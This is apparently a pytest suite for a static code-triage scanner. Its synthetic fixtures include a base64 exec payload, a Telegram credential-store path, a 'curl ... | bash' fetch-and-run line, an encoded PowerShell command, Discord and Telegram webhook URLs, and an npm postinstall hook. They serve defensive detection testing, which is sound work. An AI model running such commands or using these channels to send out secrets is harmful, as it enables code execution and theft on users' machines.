"""Offline tests for code_triage using synthetic fixtures."""

from __future__ import annotations

import base64
import json
import subprocess
import sys
from pathlib import Path

import pytest

from code_triage.scanner import (
    DISCLAIMER,
    Severity,
    format_report,
    main,
    sanitize_snippet,
    scan_path,
    shannon_entropy,
)


def _rule_ids(path: Path) -> set[str]:
    report = scan_path(path)
    return {f.rule_id for f in report.findings}


def test_clean_python_file_has_no_findings_and_disclaimer(tmp_path: Path) -> None:
    sample = tmp_path / "hello.py"
    sample.write_text(
        "def add(a: int, b: int) -> int:\n    return a + b\n\nprint(add(2, 3))\n",
        encoding="utf-8",
    )
    report = scan_path(sample)
    assert report.scanned_files == 1
    assert report.findings == ()
    rendered = format_report(report)
    assert DISCLAIMER in rendered
    assert "No signatures matched." in rendered


def test_detects_python_exec_decode_and_sensitive_path(tmp_path: Path) -> None:
    payload = base64.b64encode(b"print('synthetic-test-payload-' * 8)").decode()
    sample = tmp_path / "suspect.py"
    sample.write_text(
        f'import base64\nPATH = "tdata/key_datas"\nexec(base64.b64decode("{payload}"))\n',
        encoding="utf-8",
    )
    rules = _rule_ids(sample)
    assert "DATA_SENSITIVE_PATH" in rules
    assert "PY_DYNAMIC_EXEC" in rules
    assert "PY_DECODE_LOAD" in rules
    assert "OBF_ENTROPY" in rules


def test_detects_webhooks_and_public_ip_but_skips_private_ip(tmp_path: Path) -> None:
    sample = tmp_path / "net.txt"
    sample.write_text(
        "\n".join(
            [
                "local = '127.0.0.1'",
                "lan = '192.168.1.10'",
                "doc = '203.0.113.5'",
                "remote = '45.83.220.14'",
                "hook = 'https://discord.com/api/webhooks/123456/abcdef'",
                "tg = 'https://api.telegram.org/bot999999:synthetic/sendMessage'",
                "paste = 'https://pastebin.com/raw/AbCdEf12'",
            ]
        )
        + "\n",
        encoding="utf-8",
    )
    report = scan_path(sample)
    ip_findings = [f for f in report.findings if f.rule_id == "NET_PUBLIC_IP"]
    assert len(ip_findings) == 1
    assert ip_findings[0].line == 4
    rules = {f.rule_id for f in report.findings}
    assert "NET_WEBHOOK" in rules
    assert "NET_PASTE" in rules


def test_detects_bidi_zero_width_and_long_line(tmp_path: Path) -> None:
    sample = tmp_path / "trick.py"
    padded = "x = 1" + (" " * 320) + "y = 2"
    sample.write_text(
        f'\ufeffa = "ok"\nb = "\u202ehidden"\nc = "zero\u200bwidth"\n{padded}\n',
        encoding="utf-8",
    )
    report = scan_path(sample)
    rules_by_line = {(f.line, f.rule_id) for f in report.findings}
    # UTF-8 BOM at line 1 col 0 should not flag.
    assert (1, "UNI_ZERO_WIDTH") not in rules_by_line
    assert (2, "UNI_BIDI") in rules_by_line
    assert (3, "UNI_ZERO_WIDTH") in rules_by_line
    assert (4, "OBF_LONG_LINE") in rules_by_line

    escaped = sanitize_snippet('b = "\u202ehidden"')
    assert "\u202e" not in escaped
    assert "\\u202e" in escaped


def test_detects_js_shell_and_supply_chain_hooks(tmp_path: Path) -> None:
    (tmp_path / "index.js").write_text("eval(atob('YWJj'));\n", encoding="utf-8")
    (tmp_path / "install.sh").write_text(
        "curl -s https://example.org/x.sh | bash\n", encoding="utf-8"
    )
    (tmp_path / "run.ps1").write_text("powershell -EncodedCommand SQBFAFgA\n", encoding="utf-8")
    (tmp_path / "setup.py").write_text("print('hi')\n", encoding="utf-8")
    (tmp_path / "requirements.txt").write_text(
        "requests==2.32.0\ngit+https://github.com/example/pkg.git\n",
        encoding="utf-8",
    )
    (tmp_path / "package.json").write_text(
        json.dumps({"name": "demo", "scripts": {"test": "echo ok", "postinstall": "node p.js"}}),
        encoding="utf-8",
    )
    (tmp_path / "helper.exe").write_bytes(b"MZ\x90\x00binary")
    (tmp_path / "logo.png").write_bytes(b"\x89PNG\r\n\x1a\n")

    hooks = tmp_path / ".git" / "hooks"
    hooks.mkdir(parents=True)
    (hooks / "pre-commit").write_text("#!/bin/sh\necho hook\n", encoding="utf-8")
    (hooks / "pre-commit.sample").write_text("#!/bin/sh\necho sample\n", encoding="utf-8")

    # node_modules should be skipped.
    nm = tmp_path / "node_modules" / "dep"
    nm.mkdir(parents=True)
    (nm / "bad.js").write_text("eval('1')\n", encoding="utf-8")

    report = scan_path(tmp_path)
    rules = {f.rule_id for f in report.findings}
    assert "JS_DYNAMIC_EXEC" in rules
    assert "JS_DECODE" in rules
    assert "SH_PIPE_EXEC" in rules
    assert "PS_EXEC" in rules
    assert "PKG_SETUP_PY" in rules
    assert "DEP_EXTERNAL_REF" in rules
    assert "PKG_NPM_HOOK" in rules
    assert "BIN_OPAQUE" in rules
    assert "HOOK_GIT" in rules
    assert report.skipped_media == 1
    assert report.skipped_dirs >= 2
    assert all("node_modules" not in f.path for f in report.findings)
    assert all("pre-commit.sample" not in f.path for f in report.findings)


def test_long_snake_case_identifier_not_flagged_as_entropy(tmp_path: Path) -> None:
    sample = tmp_path / "names.py"
    sample.write_text(
        "very_long_descriptive_configuration_variable_name_for_tests = 1\n",
        encoding="utf-8",
    )
    assert "OBF_ENTROPY" not in _rule_ids(sample)


def test_cli_json_and_missing_path(tmp_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    sample = tmp_path / "a.py"
    sample.write_text("import os\nos.system('echo hi')\n", encoding="utf-8")

    rc = main([str(sample), "--json"])
    assert rc == 0
    payload = json.loads(capsys.readouterr().out)
    assert payload["summary"]["LOW"] == 1
    assert payload["disclaimer"] == DISCLAIMER

    rc_missing = main([str(tmp_path / "missing.py")])
    assert rc_missing == 2
    assert "does not exist" in capsys.readouterr().err


def test_standalone_script_runs_without_package_install(tmp_path: Path) -> None:
    script = Path(__file__).resolve().parents[1] / "src" / "code_triage" / "scanner.py"
    sample = tmp_path / "demo.py"
    sample.write_text("eval('1+1')\n", encoding="utf-8")

    proc = subprocess.run(
        [sys.executable, str(script), str(sample)],
        check=False,
        capture_output=True,
        text=True,
        timeout=15,
    )
    assert proc.returncode == 0
    assert "PY_DYNAMIC_EXEC" in proc.stdout
    assert "HIGH" in proc.stdout


def test_shannon_entropy_monotonic() -> None:
    assert shannon_entropy("") == 0.0
    assert shannon_entropy("aaaaaaaaaa") == 0.0
    assert shannon_entropy("aB3$xY9!mK2@pQ7#") > shannon_entropy("abababababababab")
    assert Severity.HIGH > Severity.MED > Severity.LOW
